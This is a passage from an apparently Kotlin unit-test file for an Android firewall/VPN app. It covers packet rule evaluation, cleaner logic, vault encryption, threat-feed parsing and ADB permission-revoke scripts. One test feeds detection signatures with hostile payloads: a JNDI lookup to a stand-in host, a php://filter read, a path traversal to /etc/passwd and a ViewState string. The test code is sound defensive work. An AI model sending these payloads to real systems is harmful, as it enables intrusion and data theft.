            0xFD.toByte(), 0x00, 0x00, 0x10, 0x02, 0x15, 0x01, 0x73, 0, 0, 0, 0, 0, 0, 0, 0x02
        )
        val parsedUla = PacketInspector.parse(buildIpv6UdpPacket(ulaPeer, 443), 48)
        val parsedLocalTun = PacketInspector.parse(buildIpv6UdpPacket(localTunDns, 53), 48)
        assertNotNull(parsedUla)
        assertNotNull(parsedLocalTun)
        assertEquals(NearbyProtocolType.PRIVATE_LAN, parsedUla!!.nearbyType)
        assertEquals(NearbyProtocolType.NONE, parsedLocalTun!!.nearbyType)
    }

    @Test
    fun v2_zeroCompromiseLockdownFgBg_adBlockerOverride_multiSim2gGuard_and_homograph() {
        val evaluator = RuleEvaluator()
        val appRule = AppRuleEntity(
            packageName = "com.example.chat",
            uid = 10950,
            appName = "Secure Chat",
            isSystemApp = false,
            allowWifi = true,
            allowSim1 = true,
            allowSim2 = true,
            allow2G = true,
            allowForeground = true,
            allowBackground = true,
            bypassLockdown = true,
            lockdownAllowForeground = true,
            lockdownAllowBackground = false,
            allowAdsOverride = false
        )
        val httpsPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 53000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 40, totalLength = 80,
            tlsSniDomain = "chat.example.org"
        )
        val adDnsPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 17, protocolName = "DNS",
            sourceIp = "10.215.173.1", destIp = "10.215.173.2",
            sourcePort = 53001, destPort = 53,
            headerLength = 20, payloadOffset = 28, payloadLength = 32, totalLength = 60,
            dnsQueryDomain = "googleads.g.doubleclick.net"
        )
        val adList = listOf(
            DnsBlocklistEntity("doubleclick.net", BlocklistCategory.ADS.name)
        )

        // 1. Zero-Compromise Lockdown: Foreground ALLOWED, Background BLOCKED even though app is whitelisted
        val lockdownPrefs = FirewallPreferences(
            isLockdownMode = true,
            adBlockerGlobalEnabled = true,
            blockHomographPhishingDns = true
        )
        val fgWifi = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.example.chat"
        )
        val bgWifi = fgWifi.copy(foregroundPackage = "com.other.launcher")

        val ldFgEval = evaluator.evaluatePacket(
            uid = 10950, rule = appRule, packet = httpsPacket,
            prefs = lockdownPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.ALLOWED, ldFgEval.decision)

        val ldBgEval = evaluator.evaluatePacket(
            uid = 10950, rule = appRule, packet = httpsPacket,
            prefs = lockdownPrefs, net = bgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.LOCKDOWN_BLOCKED, ldBgEval.decision)

        // 2. Zero-Compromise Lockdown STILL blocks Ads & Homograph phishing for whitelisted FG apps!
        val ldAdEval = evaluator.evaluatePacket(
            uid = 10950, rule = appRule, packet = adDnsPacket,
            prefs = lockdownPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.AD_BLOCKED, ldAdEval.decision)

        val homographPacket = adDnsPacket.copy(dnsQueryDomain = "xn--pple-43d.com")
        val ldHomographEval = evaluator.evaluatePacket(
            uid = 10950, rule = appRule, packet = homographPacket,
            prefs = lockdownPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.SINKHOLED, ldHomographEval.decision)
        assertEquals("HOMOGRAPH_PHISHING", ldHomographEval.threatCategory)

        // 3. Dedicated AdBlocker: per-app allowAdsOverride permits ads for that specific app while global AdBlocker stays ON
        val normalPrefs = FirewallPreferences(adBlockerGlobalEnabled = true, categoryAdsEnabled = true)
        val adBlockedEval = evaluator.evaluatePacket(
            uid = 10950, rule = appRule.copy(allowAdsOverride = false), packet = adDnsPacket,
            prefs = normalPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.AD_BLOCKED, adBlockedEval.decision)

        val adAllowedOverrideEval = evaluator.evaluatePacket(
            uid = 10950, rule = appRule.copy(allowAdsOverride = true), packet = adDnsPacket,
            prefs = normalPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.ALLOWED, adAllowedOverrideEval.decision)

        // 4. Global Multi-SIM Locks & 2G Stingray Downgrade Guard
        val sim1Net = ActiveNetworkState(
            transport = ActiveTransport.CELLULAR,
            cellularGen = CellularGen.GEN_5G,
            simSlot = SimSlot.SIM_1,
            isScreenOn = true,
            foregroundPackage = "com.example.chat"
        )
        val (sim1Locked, _) = evaluator.evaluateAppBlockedForCurrentNetwork(
            appRule, FirewallPreferences(lockSim1Global = true), sim1Net
        )
        assertTrue(sim1Locked)

        val (sim2OpenWhenSim1Locked, _) = evaluator.evaluateAppBlockedForCurrentNetwork(
            appRule, FirewallPreferences(lockSim1Global = true, lockSim2Global = false),
            sim1Net.copy(simSlot = SimSlot.SIM_2)
        )
        assertFalse(sim2OpenWhenSim1Locked)

        val (allMobileLocked, _) = evaluator.evaluateAppBlockedForCurrentNetwork(
            appRule, FirewallPreferences(lockAllMobileData = true),
            sim1Net.copy(simSlot = SimSlot.SIM_2)
        )
        assertTrue(allMobileLocked)

        val (stingray2gBlocked, _) = evaluator.evaluateAppBlockedForCurrentNetwork(
            appRule, FirewallPreferences(block2gDowngradeGlobal = true),
            sim1Net.copy(cellularGen = CellularGen.GEN_2G)
        )
        assertTrue(stingray2gBlocked)
    }

    @Test
    fun v2_cleanerClassification_10Themes_and_17DohProviders() {
        // Safe Deep Cleaner category classifier
        assertEquals(
            CleanerCategory.WHATSAPP,
            SafeStorageCleanerEngine.classifyCleanerCategory("Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video", "VID-20260101-WA0001.mp4", 4_000_000L)
        )
        assertEquals(
            CleanerCategory.SOCIAL_MEDIA,
            SafeStorageCleanerEngine.classifyCleanerCategory("Pictures/Telegram", "photo_123.jpg", 2_000_000L)
        )
        assertEquals(
            CleanerCategory.LARGE_FILES,
            SafeStorageCleanerEngine.classifyCleanerCategory("Movies/Camera", "clip.mp4", 25L * 1024L * 1024L)
        )
        assertEquals(
            CleanerCategory.DOWNLOADS_TEMP,
            SafeStorageCleanerEngine.classifyCleanerCategory("Download", "old_installer.apk", 3_000_000L)
        )

        // 10 total themes: 5 Dark Ops + 5 Daylight Light (including 4 new light themes)
        assertEquals(10, AppThemeOption.entries.size)
        assertEquals(5, AppThemeOption.entries.count { it.isDark })
        assertEquals(5, AppThemeOption.entries.count { !it.isDark })

        // Expanded free encrypted DoH catalog (17 resolvers including Custom)
        assertEquals(17, DohProvider.entries.size)
        assertTrue(DohProvider.entries.count { it != DohProvider.CUSTOM && it.url.startsWith("https://") } == 16)
    }

    @Test
    fun v3_persistentIsolationBox_healthScore_webSandboxBlocking_and_rowLayoutModes() {
        val evaluator = RuleEvaluator()
        val isolatedPkg = "com.untrusted.sandboxed"
        val normalPkg = "com.trusted.notes"
        val isolatedRule = AppRuleEntity(
            packageName = isolatedPkg,
            uid = 10980,
            appName = "Untrusted App",
            isSystemApp = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true
        )
        val normalRule = AppRuleEntity(
            packageName = normalPkg,
            uid = 10981,
            appName = "Trusted Notes",
            isSystemApp = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true
        )
        val httpsPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 54000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 40, totalLength = 80,
            tlsSniDomain = "api.untrusted.test"
        )
        val http80Packet = httpsPacket.copy(destPort = 80)
        val lanPacket = httpsPacket.copy(destIp = "192.168.1.50", nearbyType = NearbyProtocolType.PRIVATE_LAN)

        try {
            // Arm Persistent Isolation Box — stays active across app switches until manually stopped
            IsolationBoxRuntime.setSessionForTesting(isRunning = true, packages = setOf(isolatedPkg))

            // 1. Air-Gap Offline blocks even when isolated app is open in Foreground
            val fgIsolatedNet = ActiveNetworkState(
                transport = ActiveTransport.WIFI,
                isScreenOn = true,
                foregroundPackage = isolatedPkg
            )
            val airGapPrefs = FirewallPreferences(
                isolatedPackages = setOf(isolatedPkg),
                isolationAirGapOffline = true
            )
            val airGapEval = evaluator.evaluatePacket(
                uid = 10980, rule = isolatedRule, packet = httpsPacket,
                prefs = airGapPrefs, net = fgIsolatedNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ISOLATION_BLOCKED, airGapEval.decision)

            // 2. When user switches to another app, Isolation Box stays active & seals background + LAN
            val switchedToOtherAppNet = fgIsolatedNet.copy(foregroundPackage = normalPkg)
            val sealedPrefs = FirewallPreferences(
                isolatedPackages = setOf(isolatedPkg),
                isolationAirGapOffline = false,
                isolationBlockBgAndLan = true,
                isolationBlockCleartextQuicStun = true
            )
            val bgSwitchEval = evaluator.evaluatePacket(
                uid = 10980, rule = isolatedRule, packet = httpsPacket,
                prefs = sealedPrefs, net = switchedToOtherAppNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ISOLATION_BLOCKED, bgSwitchEval.decision)
            assertEquals("ISOLATION_BG", bgSwitchEval.threatCategory)

            // 3. Even in Foreground, LAN probe and Cleartext HTTP 80 are sealed inside Isolation Box
            val fgLanEval = evaluator.evaluatePacket(
                uid = 10980, rule = isolatedRule, packet = lanPacket,
                prefs = sealedPrefs, net = fgIsolatedNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ISOLATION_BLOCKED, fgLanEval.decision)
            assertEquals("ISOLATION_LAN", fgLanEval.threatCategory)

            val fgHttpEval = evaluator.evaluatePacket(
                uid = 10980, rule = isolatedRule, packet = http80Packet,
                prefs = sealedPrefs, net = fgIsolatedNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ISOLATION_BLOCKED, fgHttpEval.decision)
            assertEquals("ISOLATION_PROTOCOL", fgHttpEval.threatCategory)

            // 4. Normal non-isolated app remains unaffected while Isolation Box is running
            val normalAppEval = evaluator.evaluatePacket(
                uid = 10981, rule = normalRule, packet = httpsPacket,
                prefs = sealedPrefs, net = switchedToOtherAppNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ALLOWED, normalAppEval.decision)

            // 5. Manually stopping Isolation Box releases the isolated app
            IsolationBoxRuntime.setSessionForTesting(isRunning = false, packages = setOf(isolatedPkg))
            val afterManualStopEval = evaluator.evaluatePacket(
                uid = 10980, rule = isolatedRule, packet = httpsPacket,
                prefs = sealedPrefs, net = switchedToOtherAppNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ALLOWED, afterManualStopEval.decision)
        } finally {
            IsolationBoxRuntime.setSessionForTesting(isRunning = false, packages = emptySet())
        }

        // 6. Intelligent Cleaner DeviceHealthSnapshot scoring (healthy vs stressed RAM/SSD)
        val healthySnap = DeviceHealthSnapshot(
            storage = StorageOverview(totalBytes = 100L, freeBytes = 70L),
            ram = RamTelemetry(totalRamBytes = 100L, availableRamBytes = 65L, isLowMemory = false),
            safeCleanableBytes = 1_000_000L
        )
        val stressedSnap = DeviceHealthSnapshot(
            storage = StorageOverview(totalBytes = 100L, freeBytes = 8L),
            ram = RamTelemetry(totalRamBytes = 100L, availableRamBytes = 10L, isLowMemory = true),
            safeCleanableBytes = 600L * 1024L * 1024L
        )
        assertTrue(healthySnap.healthScore >= 85)
        assertTrue(stressedSnap.healthScore < 50)

        // 7. Isolated Private WebApp Sandbox ad/tracker host filter
        assertTrue(isBlockedSandboxHost("ads.doubleclick.net", emptySet()))
        assertTrue(isBlockedSandboxHost("sub.tracker.example", setOf("tracker.example")))
        assertFalse(isBlockedSandboxHost("duckduckgo.com", emptySet()))

        // 8. 3-mode finger-friendly App Matrix layout enum
        assertEquals(3, AppRowLayoutMode.entries.size)
        assertTrue(AppRowLayoutMode.entries.contains(AppRowLayoutMode.SINGLE_ROW_8_BIG))
        assertTrue(AppRowLayoutMode.entries.contains(AppRowLayoutMode.THUMB_4_PLUS_4))
        assertTrue(AppRowLayoutMode.entries.contains(AppRowLayoutMode.DETAILED_CARD))
    }

    @Test
    fun bugfixRegression_isolationEnforcedInFastSinkhole_and_duplicateCleanerPreservesOriginal() {
        val evaluator = RuleEvaluator()
        val isolatedPkg = "com.isolated.bypass.test"
        val ruleBypass = AppRuleEntity(
            packageName = isolatedPkg,
            uid = 10990,
            appName = "BypassTest",
            isSystemApp = false,
            applyRules = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true
        )
        val fgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = isolatedPkg
        )
        val bgNet = fgNet.copy(foregroundPackage = "com.other.app")

        try {
            IsolationBoxRuntime.setSessionForTesting(isRunning = true, packages = setOf(isolatedPkg))

            // 1. Air-gap offline blocks in evaluateAppBlockedForCurrentNetwork even if applyRules=false
            val (blockedAirGap, reasonAirGap) = evaluator.evaluateAppBlockedForCurrentNetwork(
                rule = ruleBypass,
                prefs = FirewallPreferences(isolationAirGapOffline = true),
                net = fgNet
            )
            assertTrue(blockedAirGap)
            assertTrue(reasonAirGap.contains("Air-Gap"))

            // 2. Background seal blocks when user switches away even if applyRules=false
            val (blockedBg, reasonBg) = evaluator.evaluateAppBlockedForCurrentNetwork(
                rule = ruleBypass,
                prefs = FirewallPreferences(isolationAirGapOffline = false, isolationBlockBgAndLan = true),
                net = bgNet
            )
            assertTrue(blockedBg)
            assertTrue(reasonBg.contains("Background"))
        } finally {
            IsolationBoxRuntime.setSessionForTesting(isRunning = false, packages = emptySet())
        }

        // 3. Duplicate cleaner ALWAYS preserves 1 original copy per SHA-256 hash group
        val dupOriginal = com.example.data.model.SafeCleanerFile(
            uriString = "content://doc/orig",
            name = "photo.jpg",
            relativePath = "DCIM/photo.jpg",
            mimeType = "image/jpeg",
            sizeBytes = 200_000L,
            lastModifiedMs = 1_000L,
            category = CleanerCategory.DUPLICATES,
            isProtectedRecentOrDoc = false,
            duplicateGroupHash = "sha256_abc"
        )
        val dupCopy1 = dupOriginal.copy(
            uriString = "content://doc/copy1",
            name = "photo (1).jpg",
            relativePath = "Download/photo (1).jpg",
            lastModifiedMs = 2_000L
        )
        val dupCopy2 = dupOriginal.copy(
            uriString = "content://doc/copy2",
            name = "photo (2).jpg",
            relativePath = "Download/photo (2).jpg",
            lastModifiedMs = 3_000L
        )
        val singleOnly = dupOriginal.copy(
            uriString = "content://doc/unique",
            duplicateGroupHash = "sha256_unique"
        )

        val toDelete = com.example.ui.screens.selectRedundantDuplicateCopies(
            listOf(dupCopy2, dupOriginal, dupCopy1, singleOnly)
        )
        assertEquals(2, toDelete.size)
        assertFalse(toDelete.any { it.uriString == dupOriginal.uriString })
        assertFalse(toDelete.any { it.uriString == singleOnly.uriString })
        assertTrue(toDelete.any { it.uriString == dupCopy1.uriString })
        assertTrue(toDelete.any { it.uriString == dupCopy2.uriString })
    }

    @Test
    fun v4_paymentShield_livestreamAntiCut_and_coupledBgTrackers() {
        val evaluator = RuleEvaluator()
        val wifiNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.bank.upi"
        )
        val payRule = AppRuleEntity(
            packageName = "com.bank.upi",
            uid = 11001,
            appName = "Bank UPI",
            isSystemApp = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true,
            isPaymentApp = true
        )
        val streamRule = AppRuleEntity(
            packageName = "tv.twitch.android.app",
            uid = 11002,
            appName = "Twitch Live",
            isSystemApp = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = false,
            allowScreenOff = false,
            isLivestreamSafe = true
        )

        // 1. Payment Shield Quick Mode blocks HTTP 80, QUIC UDP 443, STUN UDP 19302, and Background leaks
        val payPrefs = FirewallPreferences(paymentShieldMode = true, blockQuicUdp443 = false, blockPlaintextHttp = false)
        val http80 = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 51000, destPort = 80,
            headerLength = 20, payloadOffset = 40, payloadLength = 20, totalLength = 60
        )
        val payHttpEval = evaluator.evaluatePacket(
            uid = 11001, rule = payRule, packet = http80, prefs = payPrefs,
            net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, payHttpEval.decision)
        assertEquals("PAYMENT_CLEARTEXT", payHttpEval.threatCategory)

        val quicPkt = http80.copy(protocolNumber = 17, protocolName = "UDP", destPort = 443)
        val payQuicEval = evaluator.evaluatePacket(
            uid = 11001, rule = payRule, packet = quicPkt, prefs = payPrefs,
            net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("PAYMENT_QUIC", payQuicEval.threatCategory)

        val payBgEval = evaluator.evaluatePacket(
            uid = 11001, rule = payRule, packet = http80.copy(destPort = 443), prefs = payPrefs,
            net = wifiNet.copy(foregroundPackage = "com.other.app"), endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.BLOCKED, payBgEval.decision)

        // 2. Livestream Anti-Cut preserves QUIC UDP 443, high PPS media bursts, and Night-Guard background playback
        val streamPrefs = FirewallPreferences(
            livestreamAntiCutEnabled = true,
            blockQuicUdp443 = true,
            blockStunWebRtcLeaks = true,
            ddosProtectionEnabled = true,
            ddosPpsThreshold = 5,
            nightScheduleEnabled = true,
            nightStartHour = 0,
            nightEndHour = 23
        )
        val streamBgNet = wifiNet.copy(foregroundPackage = "com.other.app")
        var streamLastDecision = PacketDecision.ALLOWED
        val now = System.currentTimeMillis()
        repeat(15) {
            streamLastDecision = evaluator.evaluatePacket(
                uid = 11002, rule = streamRule, packet = quicPkt, prefs = streamPrefs,
                net = streamBgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                nowMs = now, hourOfDay = 2
            ).decision
        }
        assertEquals(PacketDecision.ALLOWED, streamLastDecision)

        // 3. Coupled Background Tracker Auto-Block activates whenever strict/block mode is ON
        val uncoupledPrefs = FirewallPreferences(
            blockBackgroundTrackersGlobal = false,
            autoBlockBgTrackersWithStrictMode = true,
            isLockdownMode = false,
            lockAllMobileData = false,
            lockSim1Global = false,
            lockSim2Global = false,
            adBlockerGlobalEnabled = false
        )
        assertFalse(uncoupledPrefs.isEffectiveBgTrackersBlocked())
        val coupledLockdownPrefs = uncoupledPrefs.copy(isLockdownMode = true)
        assertTrue(coupledLockdownPrefs.isEffectiveBgTrackersBlocked())
        val coupledRule = AppRuleEntity(
            packageName = "com.any.app", uid = 11003, appName = "AnyApp", isSystemApp = false,
            blockBackgroundTrackers = false
        )
        val (bgTrackerBlocked, _) = evaluator.evaluateAppBlockedForCurrentNetwork(
            coupledRule,
            uncoupledPrefs.copy(lockSim1Global = true),
            ActiveNetworkState(transport = ActiveTransport.CELLULAR, simSlot = SimSlot.SIM_1)
        )
        assertTrue(bgTrackerBlocked)
    }

    @Test
    fun v4_ipv6MappedSsrf_exploitPayloads_vaultCrypto_cloudFeedParser_and_thumbnailsCleaner() {
        // 1. IPv4-mapped IPv6 bypass & Cloud Metadata SSRF detection
        assertTrue(PacketInspector.isPrivateOrMetadataIp("::ffff:192.168.1.50"))
        assertTrue(PacketInspector.isPrivateOrMetadataIp("::ffff:169.254.169.254"))
        assertTrue(PacketInspector.isCloudMetadataIp("::ffff:169.254.169.254"))
        assertTrue(PacketInspector.isCloudMetadataIp("fd00:ec2::254"))
        assertFalse(PacketInspector.isPrivateOrMetadataIp("93.184.216.34"))

        // 2. Multi-stack exploit signatures (PHP / .NET / JNDI / LFI)
        assertNotNull(PacketInspector.inspectUrlOrPayloadForExploit("GET /?file=php://filter/convert.base64-encode HTTP/1.1"))
        assertNotNull(PacketInspector.inspectUrlOrPayloadForExploit("POST /login.aspx __VIEWSTATE=wEPDwUK"))
        assertNotNull(PacketInspector.inspectUrlOrPayloadForExploit("User-Agent: \${jndi:ldap://evil.test/a}"))
        assertNotNull(PacketInspector.inspectUrlOrPayloadForExploit("GET /../../etc/passwd HTTP/1.1"))

        // 3. VaultCrypto AES-256-GCM encrypt/decrypt round-trip + password generator & meter
        val secret = "SuperS3cure!Pass#2026"
        val encrypted = com.example.data.local.VaultCrypto.encrypt(secret, contextSeed = "unit_test_seed")
        assertTrue(encrypted.startsWith("v1:"))
        assertFalse(encrypted.contains(secret))
        assertEquals(secret, com.example.data.local.VaultCrypto.decrypt(encrypted, contextSeed = "unit_test_seed"))

        val generated = com.example.data.local.VaultCrypto.generateStrongPassword(length = 22)
        assertEquals(22, generated.length)
        assertTrue(com.example.data.local.VaultCrypto.evaluatePasswordStrength(generated) >= 85)
        assertTrue(com.example.data.local.VaultCrypto.evaluatePasswordStrength("12345") <= 35)

        // 4. CloudThreatUpdater parser supports hosts, Adblock, and plain lists while filtering localhost
        val sampleFeed = """
            # Comment line
            0.0.0.0 malware.example.org
            127.0.0.1 localhost
            ||phishing-login.example.net^
            c2-beacon.bad.org
            bad.local
        """.trimIndent()
        val parsed = com.example.vpn.CloudThreatUpdater.parseHostFeedLines(sampleFeed)
        assertEquals(listOf("malware.example.org", "phishing-login.example.net", "c2-beacon.bad.org"), parsed)

        // 5. SafeStorageCleanerEngine classifies .thumbnails, .Statuses, and .tmp under THUMBNAILS_TEMP
        assertEquals(
            CleanerCategory.THUMBNAILS_TEMP,
            SafeStorageCleanerEngine.classifyCleanerCategory("DCIM/.thumbnails", ".thumbdata4--123", 12_000_000L)
        )
        assertEquals(
            CleanerCategory.THUMBNAILS_TEMP,
            SafeStorageCleanerEngine.classifyCleanerCategory("Download", "partial_update.tmp", 500_000L)
        )
    }

    @Test
    fun v5_cloudUrlAndSha256Feeds_permissionRiskScoring_and_adbRevokeScript() {
        // 1. OpenPhish / URLhaus-style full URLs with paths & ports extract clean domains safely
        val mixedUrlFeed = """
            ! Adblock header
            https://evil-phish-portal.example.com/login/auth.php?id=99
            http://payload-drop.bad.org:8443/stage2.apk
            ||adblock-c2.example.net^
            0.0.0.0 hosts-malware.example.org
        """.trimIndent()
        val parsedHosts = com.example.vpn.CloudThreatUpdater.parseHostFeedLines(mixedUrlFeed)
        assertEquals(
            listOf(
                "evil-phish-portal.example.com",
                "payload-drop.bad.org",
                "adblock-c2.example.net",
                "hosts-malware.example.org"
            ),
            parsedHosts
        )

        // 2. Abuse.ch MalwareBazaar SHA-256 feed parser extracts valid 64-hex digests and skips comments/noise
        val shaFeed = """
            ################################################################
            # MalwareBazaar recent malware samples (SHA256)
            275A021BBFB6489E54D471899F7DB9D1663FC695EC2FE2A2C4538AABF651FD0F
            not_a_hash_123
            aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa # inline comment
            275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f
        """.trimIndent()
        val parsedHashes = com.example.vpn.CloudThreatUpdater.parseSha256FeedLines(shaFeed)
        assertEquals(
            listOf(
                "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
            ),
            parsedHashes
        )

        // 3. AppPermissionsEngine privacy risk scoring and ADB/Shizuku script generation + Core OS safety guard
        val camEntry = com.example.data.model.AppPermissionEntry(
            permissionName = android.Manifest.permission.CAMERA,
            shortLabel = "Camera",
            description = "Camera",
            domain = com.example.data.model.PermissionDomain.CAMERA_MIC,
            isOsGranted = true,
            userAllowed = false, // unchecked by user -> hasOsDrift == true
            isDangerousOrSpecial = true,
            isSpecialAppOp = false
        )
        val overlayEntry = com.example.data.model.AppPermissionEntry(
            permissionName = android.Manifest.permission.SYSTEM_ALERT_WINDOW,
            shortLabel = "Draw Over Apps",
            description = "Overlay",
            domain = com.example.data.model.PermissionDomain.SPECIAL_ELEVATED,
            isOsGranted = true,
            userAllowed = false,
            isDangerousOrSpecial = true,
            isSpecialAppOp = true
        )
        val internetEntry = com.example.data.model.AppPermissionEntry(
            permissionName = android.Manifest.permission.INTERNET,
            shortLabel = "Full Internet",
            description = "Net",
            domain = com.example.data.model.PermissionDomain.NETWORK_IDENTITY,
            isOsGranted = true,
            userAllowed = false,
            isDangerousOrSpecial = false,
            isSpecialAppOp = false
        )

        assertTrue(camEntry.hasOsDrift)
        assertTrue(overlayEntry.hasOsDrift)

        val unblockedScore = com.example.tools.AppPermissionsEngine.computePrivacyRiskScore(
            entries = listOf(camEntry, overlayEntry),
            isSideloaded = true,
            isNetworkBlocked = false
        )
        val blockedScore = com.example.tools.AppPermissionsEngine.computePrivacyRiskScore(
            entries = listOf(camEntry, overlayEntry),
            isSideloaded = true,
            isNetworkBlocked = true
        )
        assertTrue(unblockedScore > blockedScore)
        assertTrue(unblockedScore in 40..100)

        val normalAppProfile = com.example.data.model.AppPermissionProfile(
            packageName = "com.sketchy.camera",
            appName = "Sketchy Cam",
            isSystemApp = false,
            isCriticalCoreOs = false,
            installerLabel = "Sideloaded / ADB",
            isSideloaded = true,
            isNetworkBlocked = false,
            isAppLocked = false,
            privacyRiskScore = unblockedScore,
            entries = listOf(camEntry, overlayEntry, internetEntry)
        )
        val coreOsProfile = normalAppProfile.copy(
            packageName = "com.android.systemui",
            appName = "System UI",
            isSystemApp = true,
            isCriticalCoreOs = true
        )

        val adbCmds = com.example.tools.AppPermissionsEngine.buildAdbRevokeScript(listOf(normalAppProfile, coreOsProfile))
        assertEquals(2, adbCmds.size)
        assertTrue(adbCmds.contains("adb shell pm revoke com.sketchy.camera android.permission.CAMERA"))
        assertTrue(adbCmds.contains("adb shell appops set com.sketchy.camera SYSTEM_ALERT_WINDOW deny"))
        assertFalse(adbCmds.any { it.contains("com.android.systemui") })
    }

    @Test
    fun v6_lockdownEssentialOnly_streamHold_isolationIpLoc_discovery_zeroLog_and_setupAudit() {
        val evaluator = RuleEvaluator()
        val wifiFgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.chat.app"
        )
        fun tcpPacket(domain: String, destPort: Int, proto: Int = 6, destIp: String = "93.184.216.34") = ParsedPacket(
            ipVersion = 4,
            protocolNumber = proto,
            protocolName = if (proto == 17) "UDP" else "TCP",
            sourceIp = "10.215.173.1",
            destIp = destIp,
            sourcePort = 52001,
            destPort = destPort,
            headerLength = 20,
            payloadOffset = 40,
            payloadLength = 32,
            totalLength = 72,
            dnsQueryDomain = domain
        )

        // 1. Per-app Allow in Lockdown (Essential-Only): core HTTPS allowed, cleartext HTTP / ads / IP-sharing / location blocked
        val essentialApp = AppRuleEntity(
            packageName = "com.chat.app",
            uid = 10301,
            appName = "Chat App",
            isSystemApp = false,
            bypassLockdown = true,
            lockdownEssentialOnly = true,
            lockdownAllowForeground = true,
            lockdownAllowBackground = false
        )
        val lockdownPrefs = FirewallPreferences(
            isLockdownMode = true,
            adBlockerGlobalEnabled = false,
            blockBackgroundTrackersGlobal = false,
            blockIpSharingGlobal = false,
            blockLocationEndpointsGlobal = false
        )
        val coreHttpsEval = evaluator.evaluatePacket(
            uid = 10301,
            rule = essentialApp,
            packet = tcpPacket("api.chat.example", 443),
            prefs = lockdownPrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, coreHttpsEval.decision)

        val cleartextEval = evaluator.evaluatePacket(
            uid = 10301,
            rule = essentialApp,
            packet = tcpPacket("plain.chat.example", 80),
            prefs = lockdownPrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ESSENTIAL_ONLY_BLOCKED, cleartextEval.decision)

        val ipShareEval = evaluator.evaluatePacket(
            uid = 10301,
            rule = essentialApp,
            packet = tcpPacket("api.ipify.org", 443),
            prefs = lockdownPrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.IP_SHARING_BLOCKED, ipShareEval.decision)

        val locEval = evaluator.evaluatePacket(
            uid = 10301,
            rule = essentialApp,
            packet = tcpPacket("ipapi.co", 443),
            prefs = lockdownPrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.LOCATION_BLOCKED, locEval.decision)

        val adInEssentialEval = evaluator.evaluatePacket(
            uid = 10301,
            rule = essentialApp,
            packet = tcpPacket("ads.doubleclick.net", 443),
            prefs = lockdownPrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = listOf(DnsBlocklistEntity("doubleclick.net", BlocklistCategory.ADS.name))
        )
        assertTrue(adInEssentialEval.decision != PacketDecision.ALLOWED)

        // 2. Livestream Stream Hold survives Kill-Switch ON & OFF while blocking SDK telemetry & push/control
        val bigoRule = AppRuleEntity(
            packageName = "sg.bigo.live",
            uid = 10302,
            appName = "Bigo Live",
            isSystemApp = false,
            bypassLockdown = false,
            isLivestreamSafe = true,
            streamHoldEnabled = true
        )
        val streamPrefs = FirewallPreferences(
            isLockdownMode = true,
            livestreamAntiCutEnabled = true,
            streamHoldPreserveMediaOnKillSwitch = true,
            streamBlockPushAndTelemetry = true
        )
        val streamMediaEval = evaluator.evaluatePacket(
            uid = 10302,
            rule = bigoRule,
            packet = tcpPacket("live-media.bigo.tv", 443),
